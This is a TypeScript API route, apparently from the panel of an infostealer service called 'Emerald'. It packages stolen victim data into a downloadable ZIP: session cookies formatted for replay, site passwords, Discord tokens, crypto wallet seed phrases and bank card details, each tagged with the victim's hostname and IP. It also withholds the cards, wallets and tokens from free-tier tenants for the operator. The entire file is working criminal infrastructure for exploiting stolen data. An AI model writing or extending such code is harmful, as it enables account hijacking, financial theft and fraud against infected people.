import JSZip from "jszip";
import { apiUser, unauthorized } from "@/lib/api";
import { db } from "@/lib/db";
import { dataOwnerId } from "@/lib/operator";
import { isMasked } from "@/lib/visibility";
import { cookiesToNetscape, type CookieLike } from "@/lib/cookie-format";

export const dynamic = "force-dynamic";

/**
 * One-click full archive.
 *
 * Every category gets its own plain-text file inside a ZIP (Emperor-style layout):
 * cookies in Netscape format, credentials, Discord tokens, wallets, cards, autofills, keywords.
 *
 * MASKED tenants receive only `cookies.txt` with their five newest cookies â€” everything else
 * (cards, wallets, tokens) stays with the operator.
 */
const SECTIONS = [
  { key: "cookies", file: "cookies.txt", title: "Cookies" },
  { key: "passwords", file: "credentials.txt", title: "Credentials" },
  { key: "discord", file: "discord-tokens.txt", title: "Discord tokens" },
  { key: "wallets", file: "wallets.txt", title: "Crypto wallets" },
  { key: "creditcards", file: "cards.txt", title: "Bank cards" },
  { key: "autofills", file: "autofills.txt", title: "Autofills" },
  { key: "keywords", file: "keywords.txt", title: "Keywords" },
] as const;

function lineFor(category: string, d: Record<string, unknown>) {
  switch (category) {
    case "passwords":
      return `${d.url ?? ""} | ${d.username ?? ""} | ${d.password ?? ""}`;
    case "discord":
      return `${d.username ?? ""} | ${d.token ?? d.value ?? ""}`;
    case "wallets":
      return `${d.wallet ?? d.name ?? d.software ?? "wallet"} | ${d.seed ?? d.value ?? d.phrase ?? ""}`;
    case "creditcards":
      return `${d.number ?? ""} | ${d.holder ?? ""} | ${d.expiry ?? ""} | ${d.brand ?? ""}`;
    case "autofills":
      return `${d.field ?? ""} | ${d.value ?? ""}`;
    case "keywords":
      return `${d.keyword ?? d.value ?? ""} | ${d.file ?? d.path ?? ""}`;
    default:
      return JSON.stringify(d);
  }
}

export async function GET(req: Request) {
  const user = await apiUser();
  if (!user) return unauthorized();
  const ownerId = await dataOwnerId();
  const masked = isMasked(user);
  const sessionId = new URL(req.url).searchParams.get("session") || "";
  const stamp = new Date().toISOString().slice(0, 16).replace(/[:T]/g, "-");
  const zip = new JSZip();

  const rows = await db.logEntry.findMany({
    where: {
      ownerId,
      ...(sessionId ? { sessionId } : {}),
      ...(masked ? { category: "cookies" } : {}),
    },
    include: { session: { select: { hostname: true, user: true, ip: true } } },
    orderBy: { createdAt: "desc" },
    take: masked ? 2000 : 200000,
  });

  if (masked) {
    const seen = new Set<string>();
    const cookies: CookieLike[] = [];
    for (const row of rows) {
      const d = row.data as Record<string, unknown>;
      const key = `${d.domain}|${d.name}`;
      if (seen.has(key)) continue;
      seen.add(key);
      cookies.push({
        domain: String(d.domain ?? ""),
        name: String(d.name ?? ""),
        value: String(d.value ?? ""),
        path: String(d.path ?? "/"),
        secure: d.secure !== false,
        httpOnly: Boolean(d.httpOnly),
        expires: (d.expires as number) ?? 0,
      });
      if (cookies.length >= 5) break;
    }
    zip.file("cookies.txt", cookiesToNetscape(cookies, "emerald"));
    zip.file(
      "README.txt",
      "Emerald free export\nContains the five newest cookies only.\nCredentials, Discord tokens, wallets and cards are operator-only.\n",
    );
  } else {
    zip.file(
      "README.txt",
      [
        "Emerald full archive",
        `Generated ${new Date().toISOString()}`,
        `Owner: ${user.email}`,
        "",
        "cookies.txt      â€“ Netscape cookie jar (Cookie-Editor / curl compatible)",
        "credentials.txt  â€“ url | username | password",
        "discord-tokens.txt â€“ username | token",
        "wallets.txt      â€“ wallet | seed/phrase",
        "cards.txt        â€“ number | holder | expiry | brand",
        "autofills.txt / keywords.txt",
        "",
        "All rows are stored per client with hostname + IP header lines.",
      ].join("\n"),
    );

    for (const section of SECTIONS) {
      const sectionRows = rows.filter((r) => r.category === section.key);
      if (sectionRows.length === 0) continue;

      if (section.key === "cookies") {
        // Grouped per client so jars stay usable one by one.
        const byHost = new Map<string, CookieLike[]>();
        for (const row of sectionRows) {
          const d = row.data as Record<string, unknown>;
          const host = `${row.session.hostname} ${row.session.ip}`;
          const list = byHost.get(host) ?? [];
          list.push({
            domain: String(d.domain ?? ""),
            name: String(d.name ?? ""),
            value: String(d.value ?? ""),
            path: String(d.path ?? "/"),
            secure: d.secure !== false,
            httpOnly: Boolean(d.httpOnly),
            expires: (d.expires as number) ?? 0,
          });
          byHost.set(host, list);
        }
        const out: string[] = [];
        for (const [host, list] of byHost) out.push(cookiesToNetscape(list, host));
        zip.file(section.file, out.join("\n"));
        continue;
      }

      const lines: string[] = [`# ${section.title}`];
      let lastHost = "";
      for (const row of sectionRows) {
        const host = `${row.session.hostname} (${row.session.user} / ${row.session.ip})`;
        if (host !== lastHost) {
          lines.push("", `## ${host}`);
          lastHost = host;
        }
        lines.push(lineFor(row.category, row.data as Record<string, unknown>));
      }
      zip.file(section.file, lines.join("\n"));
    }
  }

  const buffer = await zip.generateAsync({ type: "nodebuffer", compression: "DEFLATE" });
  return new Response(buffer as unknown as BodyInit, {
    headers: {
      "content-type": "application/zip",
      "content-disposition": `attachment; filename="emerald-${masked ? "cookies" : "dump"}-${stamp}.zip"`,
      "cache-control": "no-store",
    },
  });
}
